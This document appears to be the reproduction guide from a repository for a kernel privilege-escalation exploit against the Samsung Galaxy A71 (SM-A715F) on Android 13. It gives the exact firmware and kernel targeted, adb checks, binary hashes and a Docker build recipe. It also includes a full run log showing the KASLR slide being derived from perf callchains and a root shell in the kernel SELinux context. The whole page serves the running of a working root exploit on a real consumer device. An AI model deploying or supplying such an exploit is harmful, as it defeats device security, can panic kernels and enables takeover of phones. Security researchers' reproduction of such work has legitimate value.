# Reproducing and verifying

## Test environment

The exploit was developed and verified against this exact configuration. Nothing
else was tested.

| | |
|---|---|
| Device | Samsung Galaxy A71, `SM-A715F`, board `a71naxx` |
| Android | 13 (SDK 33), stock ROM |
| Kernel | `4.14.190-27200287-abA715FXXSBDXB1` |
| Bootloader | `A715FXXSBDXB1` |
| Memory model | 4 KB pages, 39-bit VA |
| Link base | `_text = 0xffffff8008080000` |
| Bootloader state at test time | locked |
| Root present at test time | none (no Magisk, no `su`) |
| Host | Windows, `cmd.exe`, adb on `PATH` |
| Build host | Docker, `ubuntu:20.04`, GCC 9.4.0, binutils 2.34 |

## Before anything else

Three values must match, or the offsets are wrong:

```sh
adb shell getprop ro.product.device    # a71naxx
adb shell getprop ro.bootloader        # A715FXXSBDXB1
adb shell uname -r                     # 4.14.190-27200287-abA715FXXSBDXB1
```

Also confirm the device is the only one attached, or pass `-s`:

```sh
adb devices
```

## Verify the binaries

Everything distributed here can be checked against the recorded hashes:

```sh
sha256sum -c SHA256SUMS
```

Expected:

```
l11: OK
rsh: OK
slide: OK
perfleak: OK
blmap.bin: OK
```

If you would rather not run a binary you did not build, rebuild it — see below —
and compare. A mismatch between the checked-in binary and a clean rebuild from
the committed source is the most serious bug this project can have; report it.

## Reproduce the build

```sh
docker build -t a71kbuild - <<'EOF'
FROM ubuntu:20.04
ENV DEBIAN_FRONTEND=noninteractive
RUN apt-get update && apt-get install -y --no-install-recommends \
      gcc-aarch64-linux-gnu libc6-dev-arm64-cross ca-certificates && \
    rm -rf /var/lib/apt/lists/*
EOF

sh build.sh
```

With that base image the four binaries rebuild **byte for byte identically**;
this was verified against `SHA256SUMS` before release. A different toolchain
version will usually still produce working binaries, but different bytes — do not
treat that as a mismatch in the source.

`sh build.sh clean` adds `-Werror`. The tree is clean today.

## Expected end-to-end result

First run on a fresh boot, with the phone awake and idle:

```
device : <serial>  (a71naxx)
selinux: enforce=1
slide  : deriving from perf callchains...
         sample 1: SLIDE 0xb8000 score 1973 (needs a confirming sample)
         sample 2: SLIDE 0xb8000 score 1822 (confirmed)
slide  : 0xb8000
rsh    : pushing /data/.l11/rsh.1234512345
exploit: l11 fops  slide=0xb8000  port=27183
         attempt 1: the root script ran
receipt:
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
u:r:kernel:s0
0
```

Values that differ legitimately between runs: the serial, the slide, the score,
the attempt number, the random suffix.

Values that must **not** differ: `a71naxx`, `context=u:r:kernel:s0` and the
`id` output showing `uid=0(root)`.

## Reproducibility checklist

Copy this into an issue when reporting a run.

- [ ] `ro.product.device` is `a71naxx`
- [ ] `ro.bootloader` is `A715FXXSBDXB1`
- [ ] `uname -r` is `4.14.190-27200287-abA715FXXSBDXB1`
- [ ] `sha256sum -c SHA256SUMS` passes (or binaries rebuilt from source)
- [ ] USB debugging enabled, device authorised, screen unlocked
- [ ] driver reached "the root script ran"
- [ ] `/data/.l11/root-id` shows `uid=0(root)` and `u:r:kernel:s0`
- [ ] phone rebooted afterwards (not left with a parked exploit)
- [ ] recorded: boot id, slide, both sample scores, driver attempt count
- [ ] recorded: anything unusual on screen or in `/data/local/tmp/l11.out`

## What we already know and cannot change

- The slide is per boot; a cached value is only reused when the boot id matches.
- A first run takes 1–3 minutes because two independent samples are required.
- A wrong slide is a kernel panic. That is the failure mode, not a bug.
- The exploit process parks and must not be killed; reboot to clean up.

## Where to look when it fails

[LIMITATIONS.md](LIMITATIONS.md) lists what was never tested, and
[TROUBLESHOOTING.md](TROUBLESHOOTING.md) maps the failure messages to causes.
